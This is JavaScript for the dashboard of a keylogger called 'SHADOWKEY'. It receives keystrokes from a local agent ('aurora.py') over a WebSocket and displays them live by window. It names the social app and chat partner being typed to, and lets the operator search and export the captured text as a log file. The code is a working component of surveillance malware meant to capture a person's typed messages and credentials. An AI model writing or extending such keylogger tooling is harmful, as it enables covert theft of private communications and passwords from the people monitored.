/* SHADOWKEY — front-end logic */

// ===== Utils =====
const $ = s => document.querySelector(s);
const $$ = s => Array.from(document.querySelectorAll(s));
const pad = n => String(n).padStart(2, '0');
const escapeHtml = s => String(s).replace(/[&<>"']/g, c => ({
  '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;'
}[c]));

// ===== Particle background =====
const canvas = $('#particles');
const ctx = canvas.getContext('2d');
let particles = [];
function resize() { canvas.width = innerWidth; canvas.height = innerHeight; }
addEventListener('resize', resize); resize();

class P {
  constructor() { this.reset(); this.y = Math.random() * canvas.height; }
  reset() {
    this.x = Math.random() * canvas.width;
    this.y = Math.random() * canvas.height;
    this.vx = (Math.random() - 0.5) * 0.3;
    this.vy = (Math.random() - 0.5) * 0.3;
    this.r = Math.random() * 1.4 + 0.3;
    this.a = Math.random() * 0.5 + 0.1;
    this.c = ['0,255,136', '0,179,255', '168,85,247'][Math.floor(Math.random() * 3)];
  }
  update() {
    this.x += this.vx; this.y += this.vy;
    if (this.x < 0 || this.x > canvas.width) this.vx *= -1;
    if (this.y < 0 || this.y > canvas.height) this.vy *= -1;
  }
  draw() {
    ctx.beginPath();
    ctx.arc(this.x, this.y, this.r, 0, Math.PI * 2);
    ctx.fillStyle = `rgba(${this.c},${this.a})`;
    ctx.shadowBlur = 8; ctx.shadowColor = `rgba(${this.c},0.8)`;
    ctx.fill();
  }
}
for (let i = 0; i < 80; i++) particles.push(new P());
function connect() {
  for (let i = 0; i < particles.length; i++)
    for (let j = i + 1; j < particles.length; j++) {
      const dx = particles[i].x - particles[j].x, dy = particles[i].y - particles[j].y;
      const d = Math.hypot(dx, dy);
      if (d < 130) {
        ctx.beginPath();
        ctx.strokeStyle = `rgba(0,255,136,${0.12 * (1 - d / 130)})`;
        ctx.lineWidth = 0.5;
        ctx.moveTo(particles[i].x, particles[i].y);
        ctx.lineTo(particles[j].x, particles[j].y);
        ctx.stroke();
      }
    }
}
(function loop() {
  ctx.clearRect(0, 0, canvas.width, canvas.height);
  particles.forEach(p => { p.update(); p.draw(); });
  ctx.shadowBlur = 0; connect();
  requestAnimationFrame(loop);
})();

// ===== Clock / uptime =====
const startTime = Date.now();
setInterval(() => {
  const now = new Date();
  $('#clock').textContent = `${pad(now.getHours())}:${pad(now.getMinutes())}:${pad(now.getSeconds())}`;
  const up = Math.floor((Date.now() - startTime) / 1000);
  $('#uptime').textContent = `UPTIME ${pad(Math.floor(up / 3600))}:${pad(Math.floor((up % 3600) / 60))}:${pad(up % 60)}`;
  const sess = $('#sessionTime'); if (sess) sess.textContent = `${pad(Math.floor(up / 60))}:${pad(up % 60)}`;
  const sd = $('#sessDur'); if (sd) sd.textContent = `${pad(Math.floor(up / 60))}:${pad(up % 60)}`;
}, 1000);

// ===== Counters =====
function animateCounter(el, target, duration = 1500) {
  const start = parseInt(el.textContent) || 0, range = target - start, t0 = performance.now();
  (function step(t) {
    const p = Math.min((t - t0) / duration, 1), e = 1 - Math.pow(1 - p, 3);
    el.textContent = Math.floor(start + range * e).toLocaleString();
    if (p < 1) requestAnimationFrame(step);
  })(performance.now());
}

// Counters driven by real data when agent is live
let realKeyCount = 0;
function bumpKeyCounter(n) {
  realKeyCount += n;
  const counters = $$('.counter');
  if (counters[0]) counters[0].textContent = realKeyCount.toLocaleString();
}
document.querySelectorAll('.counter').forEach((el, i) => {
  const target = parseInt(el.dataset.target);
  if (target > 0) animateCounter(el, target);
});

// ===== Live KPM (derived from real key events) =====
const kpmEl = $('#kpm'), bufEl = $('#bufferSize');
let kpmWindow = []; // timestamps of recent key events
setInterval(() => {
  const now = Date.now();
  kpmWindow = kpmWindow.filter(t => now - t < 60000);
  if (kpmEl) kpmEl.textContent = kpmWindow.length;
  if (bufEl) bufEl.textContent = (realKeyCount * 0.08).toFixed(1);
}, 1000);

// ===== Active window =====
const activeWin = $('#activeWin');
let offlineWinIdx = 0;
const offlineWindows = ['— agent offline —', '— demo —', '— idle —'];
let offlineWinTimer = setInterval(() => {
  if (activeWin) activeWin.textContent = offlineWindows[offlineWinIdx++ % offlineWindows.length];
}, 4000);

// ===== Chat-partner badge =====
const chatBadge = $('#chatBadge');
const cbName    = $('#cbName');
const cbApp     = $('#cbApp');
const cbRaw     = $('#cbRaw');
let lastChatKey = '';
function updateChatBadge(chat) {
  if (!chatBadge) return;
  if (!chat) {
    // not on a social app at all — hide
    if (lastChatKey !== '__hidden__') {
      chatBadge.classList.add('hidden');
      lastChatKey = '__hidden__';
    }
    return;
  }
  const app  = chat.app || 'Social';
  const name = chat.chat || '(no chat selected)';
  const raw  = chat.raw || '';
  const key  = app + '::' + name + '::' + raw;
  if (key !== lastChatKey) {
    lastChatKey = key;
    cbName.textContent = `${app} — ${name}`;
    cbApp.textContent  = app;
    if (cbRaw) cbRaw.textContent = raw ? 'title: ' + raw : '';
    chatBadge.classList.toggle('no-name', !chat.chat);
    chatBadge.classList.remove('hidden');
    chatBadge.classList.remove('pop'); void chatBadge.offsetWidth; chatBadge.classList.add('pop');
  }
}

// ===== Feed rendering =====
const feed = $('#keylogFeed');
const viewerFeed = $('#viewerFeed');
let maxRows = 60;
let viewerPaused = false;
const allRows = []; // for search

// --- Live-line state (current row being typed into) ---
let liveRow = null;
let liveRowViewer = null;
let liveText = '';
let liveWindow = '';
let liveTs = '';
let liveLastTs = 0;
const LIVE_IDLE_MS   = 3000;  // start new line if user paused > 3s
const LIVE_MAX_CHARS = 120;   // or wraps at 120 chars

const BROWSER_SUFFIXES = [
  ' - Google Chrome', ' — Google Chrome',
  ' - Mozilla Firefox', ' — Mozilla Firefox',
  ' - Microsoft Edge', ' — Microsoft Edge',
  ' - Brave', ' — Brave',
  ' - Opera', ' — Opera',
  ' - Vivaldi', ' — Vivaldi',
];
function formatWindow(rawWin, chat) {
  if (chat && chat.app && chat.chat) return chat.app + ' — ' + chat.chat;
  if (chat && chat.app) return chat.app;
  let w = String(rawWin || '').trim();
  for (const s of BROWSER_SUFFIXES) { if (w.endsWith(s)) { w = w.slice(0, -s.length).trim(); break; } }
  return w;
}

function makeLiveRow(ts, win) {
  const row = document.createElement('div');
  row.className = 'kl-row live new';
  row.innerHTML = `
    <span class="ts">${escapeHtml(ts)}</span>
    <span class="win">${escapeHtml(win)}</span>
    <span class="input"><span class="txt"></span><span class="caret">▌</span></span>
    <span class="len">0</span>`;
  return row;
}

function finalizeLive() {
  if (liveRow) {
    liveRow.classList.remove('live');
    const caret = liveRow.querySelector('.caret'); if (caret) caret.remove();
  }
  if (liveRowViewer) {
    liveRowViewer.classList.remove('live');
    const caret = liveRowViewer.querySelector('.caret'); if (caret) caret.remove();
  }
  if (liveText) {
    allRows.unshift({ ts: liveTs, win: liveWindow, keys: liveText.split(''), len: liveText.length });
    if (allRows.length > 1000) allRows.pop();
  }
  liveRow = null; liveRowViewer = null;
  liveText = ''; liveWindow = ''; liveTs = ''; liveLastTs = 0;
}

function startLiveRow(ts, win, chat) {
  finalizeLive();
  const label = formatWindow(win, chat);
  liveTs = ts; liveWindow = label;

  liveRow = makeLiveRow(ts, label);
  feed.prepend(liveRow);
  while (feed.children.length > maxRows) feed.removeChild(feed.lastChild);

  if (viewerFeed && !viewerPaused) {
    liveRowViewer = makeLiveRow(ts, label);
    viewerFeed.prepend(liveRowViewer);
    while (viewerFeed.children.length > 300) viewerFeed.removeChild(viewerFeed.lastChild);
  }
}

function appendLiveChar(ch, ts, win, chat) {
  const now = Date.now();
  const stale   = liveLastTs && (now - liveLastTs) > LIVE_IDLE_MS;
  const tooLong = liveText.length >= LIVE_MAX_CHARS;
  const label   = formatWindow(win, chat);
  // compare by the formatted label so we don't split lines on a title twitch
  const winChanged = liveWindow && label && liveWindow !== label;
  if (!liveRow || stale || tooLong || winChanged) startLiveRow(ts, win, chat);
  liveLastTs = now;
  liveText += ch;
  if (liveRow) {
    liveRow.querySelector('.txt').textContent = liveText;
    liveRow.querySelector('.len').textContent = liveText.length;
    const winEl = liveRow.querySelector('.win');
    if (winEl && winEl.textContent !== label) winEl.textContent = label;
  }
  if (liveRowViewer) {
    liveRowViewer.querySelector('.txt').textContent = liveText;
    liveRowViewer.querySelector('.len').textContent = liveText.length;
    const winEl = liveRowViewer.querySelector('.win');
    if (winEl && winEl.textContent !== label) winEl.textContent = label;
  }
}

function pushRow(data, animate = true) {
  allRows.unshift(data);
  if (allRows.length > 1000) allRows.pop();

  const text = (data.keys || []).join('');
  const html = `
    <span class="ts">${escapeHtml(data.ts)}</span>
    <span class="win">${escapeHtml(data.win)}</span>
    <span class="input"><span class="txt">${escapeHtml(text)}</span></span>
    <span class="len">${data.len}</span>`;

  const row = document.createElement('div');
  row.className = 'kl-row' + (animate ? ' new' : '');
  row.innerHTML = html;
  feed.prepend(row);
  while (feed.children.length > maxRows) feed.removeChild(feed.lastChild);

  if (viewerFeed && !viewerPaused) {
    const row2 = document.createElement('div');
    row2.className = 'kl-row' + (animate ? ' new' : '');
    row2.innerHTML = html;
    viewerFeed.prepend(row2);
    while (viewerFeed.children.length > 300) viewerFeed.removeChild(viewerFeed.lastChild);
  }
}

// ===== Empty state (when agent offline) =====
function showEmptyState() {
  feed.innerHTML = `
    <div class="empty-state">
      <div class="empty-icon">
        <svg width="48" height="48" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.5" stroke-linecap="round" stroke-linejoin="round">
          <rect x="2" y="6" width="20" height="12" rx="2"/>
          <path d="M6 10h.01M10 10h.01M14 10h.01M18 10h.01M6 14h12"/>
        </svg>
      </div>
      <h3>Waiting for keystrokes…</h3>
      <p>Start <code>aurora.py</code> and your real keys will stream here.</p>
    </div>`;
}
function clearEmptyState() {
  const e = feed.querySelector('.empty-state');
  if (e) feed.innerHTML = '';
}

// ===== Status UI =====
const liveStatus = $('#liveStatus');
const statusText = liveStatus?.querySelector('.live-text');
const banner = $('#offlineBanner');

function setStatus(state) {
  if (!statusText) return;
  if (state === 'live') {
    statusText.textContent = 'LIVE • CAPTURING';
    liveStatus.style.borderColor = 'var(--green)';
    banner?.classList.add('hidden');
  } else if (state === 'connecting') {
    statusText.textContent = 'CONNECTING…';
  } else {
    statusText.textContent = 'DEMO • AGENT OFFLINE';
    banner?.classList.remove('hidden');
  }
}

// ===== Aurora WebSocket bridge =====
const WS_URL = 'ws://127.0.0.1:8765';
let ws = null, reconnectTimer = null, autoReconnect = true;

function connectAurora() {
  setStatus('connecting');
  try { ws = new WebSocket(WS_URL); }
  catch { scheduleReconnect(); return; }

  ws.onopen = () => {
    setStatus('live');
    clearEmptyState();
    feed.innerHTML = '';
    allRows.length = 0;
    liveRow = null; liveRowViewer = null; liveText = ''; liveWindow = ''; liveTs = ''; liveLastTs = 0;
    if (offlineWinTimer) { clearInterval(offlineWinTimer); offlineWinTimer = null; }
    toast('Aurora connected · capturing live');
  };
  ws.onmessage = (ev) => {
    let d; try { d = JSON.parse(ev.data); } catch { return; }
    if (d.type === 'key') {
      appendLiveChar(d.ch, d.ts, d.window || 'unknown', d.chat);
      updateChatBadge(d.chat);
      kpmWindow.push(Date.now());
      bumpKeyCounter(1);
    } else if (d.type === 'flush') {
      finalizeLive();
      updateChatBadge(d.chat);
    } else if (d.type === 'keys') {
      pushRow({ ts: d.ts, win: d.window || 'unknown', keys: d.keys || [], len: d.len || 0 });
      kpmWindow.push(...new Array(d.keys?.length || 0).fill(Date.now()));
      bumpKeyCounter(d.keys?.length || 0);
    } else if (d.type === 'stats') {
      if (activeWin && d.window) activeWin.textContent = formatWindow(d.window, d.chat);
      updateChatBadge(d.chat);
    } else if (d.type === 'hello') {
      toast('Hello from ' + (d.host || 'aurora'));
    }
  };
  ws.onclose = () => {
    setStatus('demo');
    if (!offlineWinTimer) offlineWinTimer = setInterval(() => {
      if (activeWin) activeWin.textContent = offlineWindows[offlineWinIdx++ % offlineWindows.length];
    }, 4000);
    showEmptyState();
    if (autoReconnect) scheduleReconnect();
  };
  ws.onerror = () => { try { ws.close(); } catch {} };
}
function scheduleReconnect() {
  if (reconnectTimer) return;
  reconnectTimer = setTimeout(() => { reconnectTimer = null; connectAurora(); }, 4000);
}

// boot
showEmptyState();
connectAurora();

// ===== Smooth nav scroll =====
$$('.nav-links a').forEach(a => {
  a.addEventListener('click', e => {
    const href = a.getAttribute('href');
    if (a.hasAttribute('data-modal-open')) return;
    if (href && href.startsWith('#') && href.length > 1) {
      e.preventDefault();
      document.querySelector(href)?.scrollIntoView({ behavior: 'smooth', block: 'start' });
      $$('.nav-links a').forEach(x => x.classList.remove('active'));
      a.classList.add('active');
    }
  });
});

// ===== Offline banner actions =====
$('#obCopyBtn')?.addEventListener('click', () => {
  const cmd = $('#obCmd').textContent;
  navigator.clipboard?.writeText(cmd).then(() => toast('Command copied to clipboard'));
});
$('#obRetryBtn')?.addEventListener('click', () => {
  if (reconnectTimer) { clearTimeout(reconnectTimer); reconnectTimer = null; }
  try { ws?.close(); } catch {}
  toast('Reconnecting…');
  connectAurora();
});

// Start monitoring btn
$('#startMonitorBtn')?.addEventListener('click', () => {
  if (ws && ws.readyState === 1) {
    toast('Already capturing — agent is live');
  } else {
    if (reconnectTimer) { clearTimeout(reconnectTimer); reconnectTimer = null; }
    try { ws?.close(); } catch {}
    toast('Attempting to connect to aurora…');
    connectAurora();
  }
});

// View Keylogs → scroll
$('#viewKeylogsBtn')?.addEventListener('click', () => {
  $('#keylogs').scrollIntoView({ behavior: 'smooth' });
});

// Activate CTA
$('#activateBtn')?.addEventListener('click', () => {
  if (ws && ws.readyState === 1) {
    toast('ShadowKey already engaged');
  } else {
    connectAurora();
    toast('Engaging… start aurora.py if nothing happens');
  }
  // fancy pulse
  const btn = $('#activateBtn');
  btn.animate([
    { boxShadow: '0 0 0 0 rgba(0,255,136,.6)' },
    { boxShadow: '0 0 0 30px rgba(0,255,136,0)' }
  ], { duration: 800 });
});

// Button press flash
$$('.btn-primary, .btn-secondary, .btn-ghost-large').forEach(b =>
  b.addEventListener('click', () => {
    b.style.transform = 'scale(0.97)';
    setTimeout(() => b.style.transform = '', 120);
  })
);

// ===== Notifications popover =====
const notifBtn = $('#notifBtn'), notifMenu = $('#notifMenu');
notifBtn?.addEventListener('click', e => {
  e.stopPropagation();
  notifMenu.classList.toggle('hidden');
});
document.addEventListener('click', e => {
  if (!notifMenu?.contains(e.target) && e.target !== notifBtn) notifMenu?.classList.add('hidden');
});
$('#notifClear')?.addEventListener('click', () => {
  $('#notifBody').innerHTML = '<div class="dim" style="text-align:center;padding:30px;font-size:.8rem">no notifications</div>';
  document.querySelector('.notif-dot').style.display = 'none';
});

// ===== Modals =====
const modalRoot = $('#modalRoot');
function openModal(name) {
  $$('.modal').forEach(m => m.classList.remove('active'));
  const m = document.querySelector(`[data-modal="${name}"]`);
  if (!m) return;
  m.classList.add('active');
  modalRoot.classList.remove('hidden');
}
function closeModal() {
  modalRoot.classList.add('hidden');
  $$('.modal').forEach(m => m.classList.remove('active'));
}
$$('[data-modal-open]').forEach(el => {
  el.addEventListener('click', e => {
    e.preventDefault();
    openModal(el.dataset.modalOpen);
  });
});
$$('[data-close]').forEach(el => el.addEventListener('click', closeModal));
addEventListener('keydown', e => {
  if (e.key === 'Escape') closeModal();
  if (e.key === '?' && !e.ctrlKey) { e.preventDefault(); openModal('docs'); }
  if (e.key === 'f' && !e.ctrlKey && !e.altKey && document.activeElement.tagName !== 'INPUT') {
    openModal('viewer');
  }
  if (e.key === 'k' && e.ctrlKey) {
    e.preventDefault();
    feed.innerHTML = '';
    toast('Feed cleared');
  }
});

// ===== Filter chips =====
$$('.filter-bar .chip').forEach(chip => {
  chip.addEventListener('click', () => {
    const group = chip.parentElement;
    group.querySelectorAll('.chip').forEach(c => c.classList.remove('active'));
    chip.classList.add('active');
    const filter = chip.textContent.toLowerCase();
    $$('.kl-body .kl-row').forEach(row => {
      if (filter.includes('all') || filter === '24h' || filter === '7d' || filter === '30d') {
        row.style.display = '';
      } else {
        const w = row.querySelector('.win')?.textContent.toLowerCase() || '';
        row.style.display = w.includes(filter) ? '' : 'none';
      }
    });
  });
});

// Clear button in filter bar
$$('.btn-icon').forEach(b => b.addEventListener('click', () => {
  feed.innerHTML = ''; toast('Feed cleared');
}));

// ===== Viewer toolbar =====
$('#viewerSearch')?.addEventListener('input', e => {
  const q = e.target.value.toLowerCase();
  $$('#viewerFeed .kl-row').forEach(row => {
    row.style.display = row.textContent.toLowerCase().includes(q) ? '' : 'none';
  });
});
$('#viewerPause')?.addEventListener('click', e => {
  viewerPaused = !viewerPaused;
  e.target.textContent = viewerPaused ? 'RESUME' : 'PAUSE';
  e.target.classList.toggle('green', viewerPaused);
  toast(viewerPaused ? 'Viewer paused' : 'Viewer resumed');
});
$('#viewerExport')?.addEventListener('click', () => {
  const data = allRows.map(r => `${r.ts}  ${r.win.padEnd(30)}  ${r.keys.join('')}`).join('\n');
  const blob = new Blob([data], { type: 'text/plain' });
  const url = URL.createObjectURL(blob);
  const a = document.createElement('a');
  a.href = url; a.download = `shadowkey-${Date.now()}.log`;
  a.click();
  URL.revokeObjectURL(url);
  toast('Exported · ' + allRows.length + ' rows');
});

// ===== Settings toggles =====
$('#setReconnect')?.addEventListener('change', e => {
  autoReconnect = e.target.checked;
  toast('Auto-reconnect ' + (autoReconnect ? 'on' : 'off'));
});
$('#setScan')?.addEventListener('change', e => document.body.classList.toggle('no-scan', !e.target.checked));
$('#setParticles')?.addEventListener('change', e => document.body.classList.toggle('no-particles', !e.target.checked));
$('#setMaxRows')?.addEventListener('change', e => { maxRows = parseInt(e.target.value); toast('Max rows · ' + maxRows); });

// Accent swatches
$$('.sw').forEach(sw => sw.addEventListener('click', () => {
  $$('.sw').forEach(s => s.classList.remove('selected'));
  sw.classList.add('selected');
  document.documentElement.style.setProperty('--green', sw.dataset.accent);
  toast('Accent updated');
}));

// ===== Toast =====
const toastHost = $('#toasts');
function toast(msg) {
  const t = document.createElement('div');
  t.className = 'toast';
  t.innerHTML = `<span class="tdot"></span><span>${escapeHtml(msg)}</span>`;
  toastHost.appendChild(t);
  setTimeout(() => { t.classList.add('exit'); setTimeout(() => t.remove(), 300); }, 3000);
}

// ===== Section active indicator on scroll =====
const sections = ['dashboard', 'analytics', 'keylogs'].map(id => document.getElementById(id)).filter(Boolean);
addEventListener('scroll', () => {
  const y = scrollY + 120;
  let cur = sections[0]?.id;
  sections.forEach(s => { if (s.offsetTop <= y) cur = s.id; });
  $$('.nav-links a').forEach(a => a.classList.toggle('active', a.getAttribute('href') === '#' + cur));
});

// ===== Auth: role badge + logout =====
(() => {
  const role = window.AuroraAuth ? AuroraAuth.currentRole() : null;
  const label = document.getElementById('roleLabel');
  const badge = document.getElementById('roleBadge');
  if (label && role) label.textContent = role.toUpperCase();
  if (badge && role === 'admin') badge.classList.add('admin');
  const out = document.getElementById('logoutBtn');
  if (out) out.addEventListener('click', () => window.AuroraAuth?.logout());
  // Belt-and-suspenders: hotkeys restricted for view-only users
  if (role === 'user') {
    addEventListener('keydown', (e) => {
      if (e.ctrlKey && (e.key === 'k' || e.key === 'K')) e.stopImmediatePropagation();
    }, true);
  }
})();
